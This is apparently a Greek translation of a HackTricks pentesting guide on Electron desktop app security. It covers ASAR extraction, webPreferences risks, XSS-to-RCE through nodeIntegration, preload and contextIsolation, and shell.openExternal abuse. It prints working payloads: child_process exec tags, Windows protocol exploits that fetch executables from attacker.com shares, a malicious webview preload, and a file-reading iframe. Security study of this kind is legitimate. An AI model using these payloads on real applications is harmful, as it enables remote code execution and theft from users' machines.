# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Εφαρμογές επιφάνειας εργασίας Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Εισαγωγή

Το Electron συνδυάζει μια προνομιούχα κύρια διεργασία **Node.js** με διεργασίες renderer του **Chromium**. Το Electron δεν είναι πρόγραμμα περιήγησης ιστού: ο κώδικας της εφαρμογής μπορεί σκόπιμα να εκθέτει δυνατότητες όπως πρόσβαση στο σύστημα αρχείων και στο shell, επομένως η φόρτωση μη έμπιστου περιεχομένου απαιτεί αυστηρότερο σχεδιασμό ορίων από ό,τι ένας συνηθισμένος ιστότοπος.<sup>[[21]](#references)</sup>

Ο κώδικας εφαρμογών Electron συνήθως συσκευάζεται σε ένα αρχείο αρχειοθήκης `.asar`. Εξαγάγετέ το πριν εξετάσετε τον πηγαίο κώδικα:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Το `package.json` της εφαρμογής προσδιορίζει το κύριο σημείο εισόδου της. Αυτό το αρχείο δημιουργεί συνήθως παράθυρα renderer και ορίζει τις ευαίσθητες ως προς την ασφάλεια επιλογές `webPreferences`.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Το Electron έχει δύο κύριους τύπους διεργασιών:

- Κύρια διεργασία (έχει πλήρη πρόσβαση στο NodeJS)
- Διεργασία απόδοσης (θα πρέπει να έχει περιορισμένη πρόσβαση στο NodeJS για λόγους ασφαλείας)

![Εφαρμογές Electron για υπολογιστές - Εισαγωγή: Διεργασία απόδοσης (θα πρέπει να έχει περιορισμένη πρόσβαση στο NodeJS για λόγους ασφαλείας)](<../../images/image (182).png>)

Μια **διεργασία απόδοσης** θα είναι ένα παράθυρο προγράμματος περιήγησης που φορτώνει ένα αρχείο:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

Η **κύρια διεργασία** διαμορφώνει κάθε διεργασία απόδοσης, συνήθως κατά τη δημιουργία ενός `BrowserWindow`. Οι ασφαλείς ρυθμίσεις μειώνουν την πιθανότητα ένας συμβιβασμός της διεργασίας απόδοσης να οδηγήσει σε εκτέλεση εγγενούς κώδικα, αλλά δεν καθιστούν εγγενώς ασφαλές το μη έμπιστο περιεχόμενο.<sup>[[21]](#references)[[22]](#references)</sup>

Ελέγξτε τουλάχιστον αυτές τις προτιμήσεις της διεργασίας απόδοσης:<sup>[[22]](#references)</sup>

- Το **`nodeIntegration`** είναι `false` από προεπιλογή. Η ενεργοποίησή του παρέχει στην JavaScript της διεργασίας απόδοσης πρόσβαση στα API του Node.js και απενεργοποιεί επίσης το sandbox αυτής της διεργασίας.
- Το **`contextIsolation`** είναι `true` από προεπιλογή. Διαχωρίζει το πλαίσιο JavaScript της σελίδας από το πλαίσιο που χρησιμοποιείται από τα preload scripts και τα εσωτερικά στοιχεία του Electron.
- Το **`preload`** δεν έχει προεπιλεγμένη διαδρομή. Ένα διαμορφωμένο preload script εκτελείται πριν από τα scripts της σελίδας και μπορεί να εκθέτει API περιορισμένης εμβέλειας μέσω του `contextBridge`.
- Το **`sandbox`** είναι `true` από προεπιλογή από το Electron 20. Περιορίζει την πρόσβαση της διεργασίας απόδοσης στους πόρους του λειτουργικού συστήματος· η ρύθμιση `nodeIntegration: true` το απενεργοποιεί.
- Το **`nodeIntegrationInWorker`** είναι `false` από προεπιλογή και ελέγχει την ενσωμάτωση του Node.js στα Web Workers.
- Το **`nodeIntegrationInSubFrames`** είναι `false` από προεπιλογή.
  - Αν το **`nodeIntegration`** είναι **ενεργοποιημένο**, αυτό θα επέτρεπε τη χρήση των **API του Node.js** σε ιστοσελίδες που **φορτώνονται σε iframe** μέσα σε μια εφαρμογή Electron.
  - Αν το **`nodeIntegration`** είναι **απενεργοποιημένο**, τότε τα preload θα φορτώνονται στο iframe

Παράδειγμα διαμόρφωσης:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Μερικά **payloads RCE** από [εδώ](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Διαχείριση αναδυόμενων παραθύρων σε ενσωματωμένες προεπισκοπήσεις

Όταν μια εφαρμογή Electron ενσωματώνει HTML με δυνατότητα εκτέλεσης scripts και τροποποιεί τη `window.open` μόνο στην προεπισκόπηση, ένα νέο θυγατρικό frame μπορεί και πάλι να εκθέτει ένα μη τροποποιημένο API αναδυόμενων παραθύρων. Στο αναφερόμενο πρόγραμμα-πελάτη ChatGPT Classic, αυτή η κλήση άνοιξε ένα αναδυόμενο παράθυρο χωρίς χειρονομία χρήστη. Αυτό αφορούσε αποκλειστικά το συγκεκριμένο πρόγραμμα-πελάτη και η προεπισκόπηση διορθώθηκε αργότερα. Δείτε την [τεχνική αναδυόμενων παραθύρων σε θυγατρικό frame](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) για τις προϋποθέσεις του sandbox και ένα παράδειγμα.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Καταγραφή κίνησης

Τροποποιήστε τη διαμόρφωση start-main και προσθέστε τη χρήση ενός proxy όπως:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Στατική ιχνηλάτηση ορίων ASAR-to-native με REA

Το **REA** μπορεί να διαβάσει ένα ASAR ή έναν εξαγμένο κατάλογο εφαρμογής χωρίς να εκτελέσει το JavaScript bootstrap της. Το γράφημα εφαρμογής του καταγράφει σημεία εισόδου πακέτων, ενσωματωμένα modules, ρυθμίσεις `BrowserWindow` και preload, μέλη `contextBridge`, καταχωρίσεις IPC, αιτήματα για native add-ons και ταυτότητες source map. Αυτό παρέχει ένα σημείο εκκίνησης για την ιχνηλάτηση μιας δυνατότητας που εκτίθεται στον renderer προς έναν χειριστή με αυξημένα προνόμια στη βασική διεργασία.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Για μια κυριολεκτική συμβολοσειρά χαρακτηριστικού, περάστε την πλήρη εγγραφή Evidence ως `application` και αντικαταστήστε τον σπόρο με έναν που έχει παρατηρηθεί στον στόχο:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Η ίδια ροή εργασίας `trace_application_feature` δέχεται επίσης ως seed ένα παρατηρημένο literal API member, κανάλι IPC ή module. Ελέγξτε τη διαδρομή του handler που προκύπτει, τους υποψήφιους ελέγχους επικύρωσης και τη μετάβαση σε native κώδικα με βάση τις θέσεις πηγαίου κώδικα που επιστρέφονται. Ένα renderer `invoke` αντιστοιχεί μόνο σε έναν μοναδικό υποψήφιο `ipcMain.handle`/`handleOnce` στο ίδιο ακριβώς literal κανάλι· αντίστοιχα, το `send` απαιτεί έναν μοναδικό υποψήφιο `ipcMain.on`/`once`/`addListener`. Οι δυναμικοί ή διπλότυποι handlers παραμένουν ανεπίλυτοι. Ένα ζητούμενο member `.node` δεν αποτελεί επαληθευμένο native export· τα αντίστοιχα τεκμήρια Hopper/Ghidra πρέπει να έχουν το ίδιο digest τεχνουργήματος πριν εξαχθεί αυτό το συμπέρασμα. Η στατική δυνατότητα προσπέλασης δεν αποδεικνύει επίσης ότι η διαδρομή εκτελέστηκε.<sup>[[24]](#references)[[25]](#references)</sup>

Για το όριο εμπιστοσύνης renderer-to-main και την επικύρωση handler, δείτε το [RCE μέσω IPC με Electron contextIsolation](electron-contextisolation-rce-via-ipc.md).

Για συνέχεια της διερεύνησης native κώδικα δεσμευμένη σε provider, δείτε τα [Εργαλεία Reverse Engineering & Βασικές Μέθοδοι](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Επιφάνεια επίθεσης αυτόματης ενημέρωσης του Electron

Για την ακεραιότητα της ροής εκδόσεων, την επαναφορά σε παλαιότερη έκδοση, τη σύγχυση υπογεγραμμένων καναλιών και το TOCTOU αρχείων staging, δείτε τα [Όρια εμπιστοσύνης της αυτόματης ενημέρωσης του Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Τοπική έγχυση κώδικα στο Electron

Με πρόσβαση εγγραφής ή instrumentation σε εγκατεστημένη εφαρμογή, δείτε την [Τοπική έγχυση κώδικα και αλλοίωση snapshot στο Electron](electron-local-code-injection-and-snapshot-tampering.md) για διαδρομές ASAR/main-process και V8 snapshot, καθώς και τους συνδέσμους που αφορούν συγκεκριμένα λειτουργικά συστήματα.

## RCE: XSS + nodeIntegration

Αν το **nodeIntegration** έχει οριστεί σε **on**, η JavaScript μιας ιστοσελίδας μπορεί εύκολα να χρησιμοποιήσει λειτουργίες του Node.js απλώς καλώντας το `require()`. Για παράδειγμα, ο τρόπος εκτέλεσης της εφαρμογής calc στα Windows είναι:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Το script που υποδεικνύεται σε αυτήν τη ρύθμιση **φορτώνεται πριν από άλλα scripts στο renderer**, επομένως έχει **απεριόριστη πρόσβαση στα Node APIs**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Συνεπώς, το script μπορεί να εξαγάγει χαρακτηριστικά κόμβων σε σελίδες:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Αν το `contextIsolation` είναι ενεργό, αυτό δεν θα λειτουργήσει**

## RCE: XSS + contextIsolation

Το _**contextIsolation**_ εισάγει **διαχωρισμένα περιβάλλοντα μεταξύ των script της ιστοσελίδας και του εσωτερικού κώδικα JavaScript του Electron**, ώστε η εκτέλεση JavaScript κάθε κώδικα να μην επηρεάζει τον άλλο. Αυτή είναι μια απαραίτητη δυνατότητα για την εξάλειψη της πιθανότητας RCE.

Αν τα περιβάλλοντα δεν είναι απομονωμένα, ένας εισβολέας μπορεί να:

1. Εκτελέσει **αυθαίρετη JavaScript στο renderer** (XSS ή πλοήγηση σε εξωτερικούς ιστότοπους)
2. **Αντικαταστήσει την ενσωματωμένη μέθοδο** που χρησιμοποιείται στον κώδικα preload ή στον εσωτερικό κώδικα του Electron με δική του συνάρτηση
3. **Ενεργοποιήσει** τη χρήση της **αντικατασταθείσας συνάρτησης**
4. RCE;

Υπάρχουν 2 σημεία όπου μπορούν να αντικατασταθούν οι ενσωματωμένες μέθοδοι: στον κώδικα preload ή στον εσωτερικό κώδικα του Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Παράκαμψη συμβάντος κλικ

Αν υπάρχουν περιορισμοί όταν κάνετε κλικ σε έναν σύνδεσμο, ίσως μπορέσετε να τους παρακάμψετε **κάνοντας μεσαίο κλικ** αντί για κανονικό αριστερό κλικ.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE μέσω shell.openExternal

Για περισσότερες πληροφορίες σχετικά με αυτά τα παραδείγματα, δείτε [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) και [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Κατά την ανάπτυξη μιας εφαρμογής Electron για υπολογιστές, είναι ζωτικής σημασίας να διασφαλίζετε τις σωστές ρυθμίσεις για τα `nodeIntegration` και `contextIsolation`. Είναι γνωστό ότι με αυτές τις ρυθμίσεις ενεργοποιημένες αποτρέπεται αποτελεσματικά η **εκτέλεση απομακρυσμένου κώδικα (RCE) στην πλευρά του client** με στόχο τα preload scripts ή τον εγγενή κώδικα του Electron από την κύρια διεργασία.

Όταν ένας χρήστης αλληλεπιδρά με συνδέσμους ή ανοίγει νέα παράθυρα, ενεργοποιούνται συγκεκριμένοι listeners συμβάντων, οι οποίοι είναι ζωτικής σημασίας για την ασφάλεια και τη λειτουργικότητα της εφαρμογής:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Αυτοί οι ακροατές **παρακάμπτονται από την εφαρμογή επιφάνειας εργασίας**, ώστε να υλοποιηθεί η δική της **επιχειρησιακή λογική**. Η εφαρμογή αξιολογεί αν ένας σύνδεσμος στον οποίο έχει γίνει πλοήγηση θα πρέπει να ανοίξει εσωτερικά ή σε εξωτερικό πρόγραμμα περιήγησης ιστού. Αυτή η απόφαση λαμβάνεται συνήθως μέσω μιας συνάρτησης, της `openInternally`. Αν αυτή η συνάρτηση επιστρέψει `false`, αυτό υποδεικνύει ότι ο σύνδεσμος θα πρέπει να ανοίξει εξωτερικά, χρησιμοποιώντας τη συνάρτηση `shell.openExternal`.

**Ακολουθεί απλοποιημένος ψευδοκώδικας:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Οι βέλτιστες πρακτικές ασφαλείας του Electron JS συνιστούν να μην περνάτε μη έμπιστο περιεχόμενο στη συνάρτηση `openExternal`, καθώς αυτό θα μπορούσε να οδηγήσει σε RCE μέσω διαφόρων πρωτοκόλλων. Τα λειτουργικά συστήματα υποστηρίζουν διαφορετικά πρωτόκολλα που ενδέχεται να προκαλέσουν RCE. Για αναλυτικά παραδείγματα και περαιτέρω εξηγήσεις σχετικά με αυτό το θέμα, μπορείτε να ανατρέξετε σε [αυτόν τον πόρο](https://positive.security/blog/url-open-rce#windows-10-19042), ο οποίος περιλαμβάνει παραδείγματα πρωτοκόλλων των Windows που μπορούν να χρησιμοποιηθούν για την εκμετάλλευση αυτής της ευπάθειας.<sup>[[10]](#references)</sup>

Στο macOS, η συνάρτηση `openExternal` μπορεί να χρησιμοποιηθεί για την εκτέλεση αυθαίρετων εντολών, όπως στο `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Παραδείγματα εκμεταλλεύσεων πρωτοκόλλων των Windows περιλαμβάνουν:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + ευάλωτο preload IPC + shell.openExternal

Αυτή η ευπάθεια μπορεί να εντοπιστεί **[σε αυτή την αναφορά](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

Το **webviewTag** είναι μια **παρωχημένη δυνατότητα** που επιτρέπει τη χρήση του **NodeJS** στη **renderer process**, η οποία θα πρέπει να είναι απενεργοποιημένη, καθώς επιτρέπει τη φόρτωση ενός script μέσα στο context του preload, όπως:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Επομένως, ένας εισβολέας που καταφέρνει να φορτώσει μια αυθαίρετη σελίδα θα μπορούσε να χρησιμοποιήσει αυτήν την ετικέτα για να **φορτώσει ένα αυθαίρετο script προφόρτωσης**.

Στη συνέχεια, έγινε κατάχρηση αυτού του script προφόρτωσης για να καλέσει μια **ευάλωτη υπηρεσία IPC (`skype-new-window`)**, η οποία καλούσε καλούσε το **`shell.openExternal`** για να επιτύχει RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Ανάγνωση εσωτερικών αρχείων: XSS + contextIsolation

**Η απενεργοποίηση του `contextIsolation` επιτρέπει τη χρήση ετικετών `<webview>`**, παρόμοιων με τις `<iframe>`, για την ανάγνωση και την εξαγωγή τοπικών αρχείων. Ένα παρεχόμενο παράδειγμα δείχνει πώς να εκμεταλλευτείτε αυτήν την ευπάθεια για να διαβάσετε τα περιεχόμενα εσωτερικών αρχείων:<sup>[[2]](#references)</sup>

![RCE: webviewTag + ευάλωτο preload IPC + shell.openExternal - Ανάγνωση εσωτερικών αρχείων: XSS + contextIsolation: Η απενεργοποίηση του contextIsolation επιτρέπει τη χρήση ετικετών , παρόμοιων με τις , για...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Επιπλέον, παρουσιάζεται μια άλλη μέθοδος **ανάγνωσης ενός εσωτερικού αρχείου**, με έμφαση σε μια κρίσιμη ευπάθεια ανάγνωσης τοπικών αρχείων σε μια desktop εφαρμογή Electron. Αυτή περιλαμβάνει την εισαγωγή ενός script για την εκμετάλλευση της εφαρμογής και την εξαγωγή δεδομένων:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Παλιό Chromium**

Αν η έκδοση του **Chromium** που περιλαμβάνεται στην εφαρμογή είναι παλιά και έχει γνωστές ευπάθειες, μπορεί να είναι δυνατή η εκμετάλλευσή της και η μετατροπή του XSS σε RCE.<sup>[[20]](#references)</sup>\
Μπορείτε να δείτε ένα παράδειγμα σε αυτό το **writeup**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Phishing μέσω XSS με παράκαμψη regex εσωτερικών URL**

Αν εντοπίσετε XSS αλλά **δεν μπορείτε να προκαλέσετε RCE ή να κλέψετε εσωτερικά αρχεία**, μπορείτε και πάλι να δοκιμάσετε να **κλέψετε διαπιστευτήρια μέσω phishing**.<sup>[[1]](#references)</sup>

Αρχικά, εξετάστε τον κώδικα frontend για να διαπιστώσετε τι συμβαίνει όταν ανοίγεται ένα νέο URL:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Η κλήση της **`openInternally`** καθορίζει αν ένας σύνδεσμος της πλατφόρμας ανοίγει στο **παράθυρο της εφαρμογής** ή ένας πόρος τρίτου μέρους ανοίγει στο πρόγραμμα περιήγησης του συστήματος.

Αν μπορεί να παρακαμφθεί η regex λίστας επιτρεπόμενων URL της συνάρτησης—για παράδειγμα, επειδή οι τελείες σε ένα όνομα κεντρικού υπολογιστή δεν είχαν γίνει escape—ένας εισβολέας θα μπορούσε να καταχραστεί το XSS για να εμφανίσει μια πειστική προτροπή εισαγωγής διαπιστευτηρίων σε υποδομή που ελέγχει ο ίδιος:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Πρωτόκολλο `file://`

Όπως αναφέρεται στον [οδηγό ασφάλειας του Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), οι σελίδες που εκτελούνται μέσω **`file://`** έχουν ευρεία πρόσβαση σε αρχεία. Κατά συνέπεια, η **XSS μπορεί να αξιοποιηθεί για τη φόρτωση αυθαίρετων αρχείων** από το μηχάνημα του χρήστη. Ένα σωστά σχεδιασμένο **προσαρμοσμένο πρωτόκολλο** μπορεί να περιορίσει την πρόσβαση σε ένα συγκεκριμένο σύνολο αρχείων.<sup>[[21]](#references)</sup>

Για μια διαφορετική παράκαμψη του περιορισμού εμβέλειας αρχείων σε περιβάλλον worker στις προεπισκοπήσεις του desktop assistant, δείτε [Όρια εμπιστοσύνης ενσωματωμένου προγράμματος περιήγησης AI assistant](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## Remote module

Το Electron Remote module επιτρέπει στις **διεργασίες renderer να έχουν πρόσβαση στα API της κύριας διεργασίας**, διευκολύνοντας την επικοινωνία μέσα σε μια εφαρμογή Electron. Ωστόσο, η ενεργοποίηση αυτού του module εισάγει σημαντικούς κινδύνους ασφάλειας. Διευρύνει την επιφάνεια επίθεσης της εφαρμογής, καθιστώντας την πιο ευάλωτη σε ευπάθειες όπως οι επιθέσεις cross-site scripting (XSS).

> [!TIP]
> Παρόλο που το module **remote** εκθέτει ορισμένα API από τις κύριες διεργασίες στις διεργασίες renderer, δεν είναι καθόλου απλό να επιτευχθεί RCE μόνο με την κατάχρηση των στοιχείων. Ωστόσο, τα στοιχεία ενδέχεται να εκθέτουν ευαίσθητες πληροφορίες.

> [!WARNING]
> Πολλές εφαρμογές που εξακολουθούν να χρησιμοποιούν το remote module το κάνουν με τρόπο που **απαιτεί να είναι ενεργοποιημένο το NodeIntegration** στη διεργασία renderer, κάτι που αποτελεί **τεράστιο κίνδυνο ασφάλειας**.

Το ενσωματωμένο `remote` module του Electron καταργήθηκε αρχικά ως παρωχημένο και έπειτα αφαιρέθηκε· οι εφαρμογές που εξακολουθούν να χρειάζονται το μοντέλο λειτουργίας του μπορούν να χρησιμοποιήσουν το ξεχωριστό πακέτο `@electron/remote`. Λόγω των επιπτώσεων στην ασφάλεια και τις επιδόσεις, αποφύγετε την έκθεση δυνατοτήτων τύπου remote σε μη έμπιστες διεργασίες renderer.

Με το `@electron/remote`, πρέπει πρώτα να γίνει **αρχικοποίηση στην κύρια διεργασία**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Στη συνέχεια, η διεργασία renderer μπορεί να εισαγάγει αντικείμενα από τη μονάδα:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

Το **[άρθρο ιστολογίου](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** αναφέρει ορισμένες ενδιαφέρουσες **συναρτήσεις** που εκτίθενται από το αντικείμενο **`app`** της remote module:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Επανεκκινεί** την εφαρμογή **τερματίζοντας** την τρέχουσα παρουσία και **εκκινώντας** μια νέα. Χρήσιμο για **ενημερώσεις εφαρμογών** ή σημαντικές **αλλαγές κατάστασης**.
- **`app.setAppLogsPath([path])`**  
   - **Ορίζει** ή **δημιουργεί** έναν κατάλογο για την αποθήκευση των **αρχείων καταγραφής της εφαρμογής**. Τα αρχεία καταγραφής μπορούν να **ανακτηθούν** ή να **τροποποιηθούν** με τη χρήση των **`app.getPath()`** ή **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Καταχωρίζει** το τρέχον εκτελέσιμο ως τον **προεπιλεγμένο χειριστή** για ένα καθορισμένο **πρωτόκολλο**. Μπορείτε να ορίσετε μια **προσαρμοσμένη διαδρομή** και **ορίσματα**, αν χρειάζεται.
- **`app.setUserTasks(tasks)`**  
   - **Προσθέτει** εργασίες στην **κατηγορία Tasks** της **Jump List** (στα Windows). Κάθε εργασία μπορεί να καθορίζει τον τρόπο **εκκίνησης** της εφαρμογής ή τα **ορίσματα** που μεταβιβάζονται.
- **`app.importCertificate(options, callback)`**  
   - **Εισάγει** ένα **πιστοποιητικό PKCS#12** στο **χώρο αποθήκευσης πιστοποιητικών** του συστήματος (μόνο σε Linux). Μπορεί να χρησιμοποιηθεί μια **callback** για τον χειρισμό του αποτελέσματος.
- **`app.moveToApplicationsFolder([options])`**  
   - **Μετακινεί** την εφαρμογή στον **φάκελο Applications** (στο macOS). Συμβάλλει στη διασφάλιση μιας **τυπικής εγκατάστασης** για τους χρήστες Mac.
- **`app.setJumpList(categories)`**  
   - **Ορίζει** ή **καταργεί** μια **προσαρμοσμένη Jump List** στα **Windows**. Μπορείτε να καθορίσετε **κατηγορίες** για να οργανώσετε τον τρόπο εμφάνισης των εργασιών στον χρήστη.
- **`app.setLoginItemSettings(settings)`**  
   - **Ρυθμίζει** ποια **εκτελέσιμα** εκκινούν κατά τη **σύνδεση**, μαζί με τις **επιλογές** τους (μόνο σε macOS και Windows).
  
Παράδειγμα:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>module systemPreferences

Το **κύριο API** για την πρόσβαση στις προτιμήσεις συστήματος και την **εκπομπή συμβάντων συστήματος** στο Electron. Μέθοδοι όπως οι **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** και **setUserDefault** αποτελούν όλες **μέρος** αυτού του module.

**Παράδειγμα χρήσης:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Ακούει** για **εγγενείς ειδοποιήσεις macOS** χρησιμοποιώντας το NSDistributedNotificationCenter.  
* Πριν από το **macOS Catalina**, μπορούσατε να υποκλέψετε **όλες** τις κατανεμημένες ειδοποιήσεις περνώντας **nil** στο CFNotificationCenterAddObserver.  
* Μετά το **Catalina / Big Sur**, οι εφαρμογές sandboxed μπορούν ακόμη να **εγγράφονται** σε **πολλά συμβάντα** (για παράδειγμα, **κλειδώματα/ξεκλειδώματα οθόνης**, **προσαρτήσεις τόμων**, **δραστηριότητα δικτύου** κ.λπ.) καταχωρίζοντας ειδοποιήσεις **ανά όνομα**.

### **getUserDefault / setUserDefault**

* **Διασυνδέεται** με το **NSUserDefaults**, το οποίο αποθηκεύει **προτιμήσεις εφαρμογής** ή **καθολικές** προτιμήσεις στο macOS.
    
* Το **getUserDefault** μπορεί να **ανακτήσει** ευαίσθητες πληροφορίες, όπως **πρόσφατες τοποθεσίες αρχείων** ή τη **γεωγραφική τοποθεσία του χρήστη**.
    
* Το **setUserDefault** μπορεί να **τροποποιήσει** αυτές τις προτιμήσεις, επηρεάζοντας ενδεχομένως τη **διαμόρφωση** μιας εφαρμογής.
    
* Σε **παλαιότερες εκδόσεις του Electron** (πριν από την v8.3.0), ήταν **προσβάσιμη** μόνο η **τυπική σουίτα** του NSUserDefaults.

